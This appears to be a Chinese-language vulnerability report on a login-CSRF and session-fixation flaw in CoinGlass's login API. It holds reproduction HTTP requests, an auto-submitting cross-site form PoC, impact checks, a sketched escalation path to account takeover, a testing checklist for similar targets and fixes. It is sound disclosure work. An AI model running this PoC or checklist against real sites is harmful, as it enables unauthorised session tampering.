# CoinGlass 密码登录接口零 CSRF → 跨站写入受害者 at/rt（登录 CSRF / 会话固定）

## 一、结论

`POST https://fapi.coinglass.com/coin-community/api/user/login`（以及 `capi.coinglass.com` 同路径）
是 `application/x-www-form-urlencoded` 的**简单请求**，服务端对下列三项**全部不做校验**：

- `Origin`：`https://evil.example`、`null`、不带，一律 200；
- `Referer`：不校验；
- CSRF token / 一次性 nonce：接口本身不存在该参数。

因此任意异源页面用一张普通 `<form>` 自动提交验证者自己的 `mailAddress` + `password`，
响应会在**受害者浏览器**里真实落地验证者账号的票据：

```
set-cookie: at=s_<REDACTED>; Domain=coinglass.com
set-cookie: rt=l_<REDACTED>; Domain=coinglass.com
```

属性：`Path=/coin-community/api/user`、`HttpOnly=false`、`Secure=false`、`SameSite=Lax`。

**影响边界（本条最重要的一段）**：在当前 Web 实现下这个固定会话**不可用**，
因此只主张「登录 CSRF / 会话固定原语成立」，不主张账号接管：

1. `at` / `rt` 不被任何服务端端点当作鉴权凭据（Cookie / 头 / query 三种投递方式全 40000 not login）；
2. `at → obe` 的 `/user/web/session` 强制 Origin 白名单，跨站一律 403；
3. Web 端访问 www 后不会自动调 `/user/web/session`，因此 obe 永远铸不出来。

## 二、复现

### 0. 前置
- 验证者自持一个有效 CoinGlass 账号（本例 `<TEST_ACCOUNT>@<MAILBOX>`，口令 `<REDACTED>`）；
- `fapi.coinglass.com` 可达，无需受害者的任何前置状态；
- 本机有系统代理/TUN 时必须 `curl --noproxy '*'`；串行 ≥1.1s。

### 1. curl 定性（异源简单 POST 直接下发 Cookie）
```
POST /coin-community/api/user/login HTTP/2
Host: fapi.coinglass.com
Origin: https://evil.example
Content-Type: application/x-www-form-urlencoded

mailAddress=<TEST_ACCOUNT>%40<MAILBOX>&password=<REDACTED>
```
```
HTTP/2 200
set-cookie: at=s_<REDACTED>; Domain=coinglass.com
set-cookie: rt=l_<REDACTED>; Domain=coinglass.com
access-control-allow-origin: *
access-control-allow-credentials: true

{"code":"0","success":true,"data":{"id":2422942,"mailAddress":"<TEST_ACCOUNT>@<MAILBOX>",
 "accessToken":"s_<REDACTED>","mRefreshToken":"l_<REDACTED>", ...}}
```
`capi.coinglass.com` 同路径、同 Origin、同 body → 200 + 同款 Set-Cookie。

> `ACAO: *` 与 `ACAC: true` 同时出现时，带凭据的 `fetch` 会被浏览器拒绝（`*` 不允许带凭据）。
> 跨站可用的是**顶层 form 提交**，不是 XHR/fetch。

### 2. 浏览器级闭环（Playwright Chromium）
攻击页放在任意异源（本例 `http://127.0.0.1:18099/attack.html`）：
```html
<form id="f" method="POST"
      action="https://fapi.coinglass.com/coin-community/api/user/login"
      enctype="application/x-www-form-urlencoded">
  <input name="mailAddress" value="<TEST_ACCOUNT>@<MAILBOX>">
  <input name="password"    value="<REDACTED>">
</form>
<script>f.submit()</script>
```
观测：
- 提交后顶层导航落到 fapi 的 login JSON，正文回显验证者账号 `id 2422942` / `<TEST_ACCOUNT>@<MAILBOX>`；
- `context.cookies()` 实收：
  ```
  at=s_<REDACTED>  domain=.coinglass.com  path=/coin-community/api/user  httpOnly=false  secure=false  sameSite=Lax
  rt=l_<REDACTED>  同上
  ```
  ⇒ 受害者浏览器已被写入验证者的票据（登录 CSRF / 会话固定的 Cookie 层成立）。

### 3. 影响边界复核（必做，决定定级）
| 验证 | 请求 | 结果 |
|---|---|---|
| at 能否当鉴权 | `at` 以 `Cookie:` / 头 `at:` / query `?at=` 投给 `/userapi/info`、`/user/collect/list`、`/user/info` | 全部 `{"code":"40000","msg":"not login"}` |
| at 能否换会话 | `POST /coin-community/api/user/web/session`，header `obe: <at>`，`Origin: https://evil.example` / `null` / 无 | `HTTP 403 {"code":"403","msg":"Invalid session request origin"}` |
| 同上，换合法 Origin | `Origin: https://www.coinglass.com` | `200`，`set-cookie: obe=w_<REDACTED>; Max-Age=604800; Secure; HttpOnly; SameSite=Lax` |
| 浏览器是否自动激活 | 打开 www 的 `/login`、`/account`、`/pro/dashboard`，页面内 `fetch(...,{credentials:'include'})` 调 `/userapi/info` | 全程无 `/user/web/session` 请求；`/userapi/info` 全部 `40000 not login` |
| 写端点 | `POST /user/update/base/info`，`Origin: evil` vs `Origin: www` | evil → 403；www → 200 `{"code":"0"}`；GET 打写端点 → `40001 Server Error`（无状态变更） |

## 三、判据速查（换同类目标时套这四条）

1. 登录端点接受 `Origin: https://evil.example` 的 form-urlencoded POST → 无 CSRF 防护的第一证据。
2. 该响应**带 Set-Cookie 且 Cookie 是父域 Domain**（不是只管 API 子域）→ 有能力污染 www 会话。
3. Cookie 属性缺 `HttpOnly` / `Secure` → 后续若有子域脚本执行即可读取（升级链的燃料）。
4. **票据有没有消费端**：把票据按 `Cookie` / 头 / query 三路投给受保护端点；把票据投给换会话端点。
   都没回 200 带用户身份 ⇒ 只能定 low（原语成立、无影响）。

## 四、升级路径（尚未取得，别当已实现）

若任意 `*.coinglass.com` 子域能在 `/coin-community/api/user` 路径取得脚本执行
（例如子域 XSS / 供应链投毒 / 子域接管），则可：
1. 读非 HttpOnly 的 `at`；
2. 以 `Origin: https://www.coinglass.com` 调 `/user/web/session` 换出 7 天 `obe`；
3. `obe` 读 `/userapi/info` 得 PII / API key → 账号接管。

## 五、常见误判

- **只看「请求发出去了」**：跨站 form POST 一定发得出去，重点是响应 Set-Cookie 有没有被浏览器收下
  （用 `context.cookies()` 看，不要只看响应头）。
- **用 fetch 测**：`ACAO: *` + 带凭据会被浏览器拒，误判「不能跨站」；跨站路径是顶层导航/form。
- **用 fapi 自身 Origin 测 `/user/web/session`**：白名单只放行 `https://www.coinglass.com`，
  用别的 Origin 得 403 就宣称「已修复」是错的。
- **定级过度**：把 cookie 层落点直接写成「账号接管」。必须跑完第三节的消费端复核。
- **代理污染**：走系统/平台代理会得到 000 或改写 body，`--noproxy '*'` 后复测。

## 六、修复方向（供报告用）

1. 登录接口校验 `Origin` / `Referer` 白名单，或引入一次性 CSRF token（按会话绑定）。
2. 登录响应改为只在同源 `www` 铸 `obe`，不要向父域写 `at`/`rt`。
3. `at`/`rt` 补 `Secure; HttpOnly; SameSite=Strict`，并缩短 `at` 生命周期。